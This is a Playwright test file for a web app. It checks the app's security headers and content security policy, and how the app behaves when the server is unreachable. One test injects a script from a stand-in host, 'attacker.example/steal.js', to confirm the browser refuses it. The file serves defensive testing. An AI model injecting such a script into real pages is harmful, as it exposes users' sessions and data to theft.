import { spawn } from "node:child_process";
import { expect, test } from "./fixtures";
import en from "../messages/en.json";
import { as } from "./staff";
import { signIn } from "./support";

// What the browser is told to refuse on every answer, and what a person sees when the server cannot be reached.

for (const path of ["/en/sign-in", "/icon.svg", "/en/app"]) {
  test(`${path} tells the browser what to refuse`, async ({ request }) => {
    const headers = (await request.get(path, { maxRedirects: 0 })).headers();
    const policy = headers["content-security-policy"] ?? "";
    for (const rule of ["default-src 'self'", "object-src 'none'", "base-uri 'self'", "form-action 'self'", "frame-ancestors 'none'"]) {
      expect(policy).toContain(rule);
    }
    expect(policy).not.toContain("'unsafe-eval'");
    expect(headers["x-content-type-options"]).toBe("nosniff");
    expect(headers["referrer-policy"]).toBe("same-origin");
    expect(headers["permissions-policy"]).toContain("camera=()");
    expect(headers["strict-transport-security"]).toContain("max-age=");
  });
}

test("the app's own pages break none of those rules, and a foreign script is refused", async ({ page }) => {
  const refused: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error" && message.text().includes("Content Security Policy")) refused.push(message.text());
  });
  await as(page, "seller");
  for (const path of ["/en/app", "/en/app/leads", "/en/app/customers", "/en/app/bookings", "/en/app/calendar", "/en/app/settings"]) {
    await page.goto(path);
    await expect(page.getByRole("heading", { level: 1 })).toBeVisible();
  }
  expect(refused).toEqual([]);

  await page.evaluate(() => {
    const script = document.createElement("script");
    script.src = "https://attacker.example/steal.js";
    document.head.append(script);
  });
  await expect.poll(() => refused.length).toBe(1);
  expect(refused[0]).toContain("attacker.example");
});

test("sign-in that cannot reach the server offers a retry instead of a blank page", async ({ page }) => {
  await page.goto("/en/sign-in");
  await page.route("**/*", (route, request) => (request.method() === "POST" ? route.abort() : route.continue()));
  await signIn(page, "en", "nobody@fe1.test", en.SignIn, "not-the-password");
  await expect(page.getByRole("heading", { name: en.Error.title })).toBeVisible();
  await expect(page.getByText(en.Error.body)).toBeVisible();
  await page.unroute("**/*");
  await page.getByRole("button", { name: en.Error.retry }).click();
  await expect(page.getByLabel(en.SignIn.email)).toBeVisible();
});

test("an unreachable server is an error with a reference in the log, never a sign-out", async ({ page }, info) => {
  test.setTimeout(180_000);
  // The same built app, with a database address that nobody answers on.
  const origin = `http://127.0.0.1:${info.project.name === "desktop" ? 3102 : 3101}`;
  let log = "";
  const server = spawn(
    process.execPath,
    ["node_modules/next/dist/bin/next", "start", "--port", new URL(origin).port, "--hostname", "127.0.0.1"],
    { env: { ...process.env, SUPABASE_URL: "http://127.0.0.1:59999" } },
  );
  server.stdout.on("data", (part) => (log += part));
  server.stderr.on("data", (part) => (log += part));
  const logged = () => log.split("\n").filter((line) => line.includes('"event":"request_error"')).join("\n");
  // A slow answer can bring the server's "this part failed" marks before the error page. React then reports each part to the
  // window (error 419) with the reference of its server error. Only those, only from this server, and each must be in its log.
  const failedParts: string[] = [];
  await page.exposeFunction("failedPart", (reference: string) => void failedParts.push(reference));
  await page.addInitScript((outage) => {
    if (location.origin !== outage) return;
    addEventListener("error", (event) => {
      const error = event.error as { message: string; digest?: string } | null;
      if (!error?.digest || !error.message.startsWith("Minified React error #419")) return;
      event.preventDefault();
      (window as unknown as { failedPart: (reference: string) => void }).failedPart(error.digest);
    });
  }, origin);
  try {
    await expect.poll(() => log, { timeout: 60_000 }).toContain("Ready");
    await as(page, "seller");
    for (const path of ["/en/app", "/en/app/leads"]) {
      await page.goto(`${origin}${path}`);
      await expect(page.getByRole("heading", { level: 1, name: en.Error.title })).toBeVisible();
      expect(new URL(page.url()).pathname).toBe(path);
      const reference = /Error reference: (\S+)/.exec(await page.locator("body").innerText())?.[1];
      expect(reference).toBeTruthy();
      await expect.poll(logged).toContain(`"reference":"${reference}"`);
    }
  } finally {
    server.kill();
  }
  // The outage said nothing about the session, so the person is still signed in.
  await page.goto("/en/app");
  await expect(page).toHaveURL(/\/en\/app$/);
  await expect(page.getByRole("heading", { name: en.Error.title })).toHaveCount(0);
  for (const reference of failedParts) expect(logged()).toContain(`"reference":"${reference}"`);
});
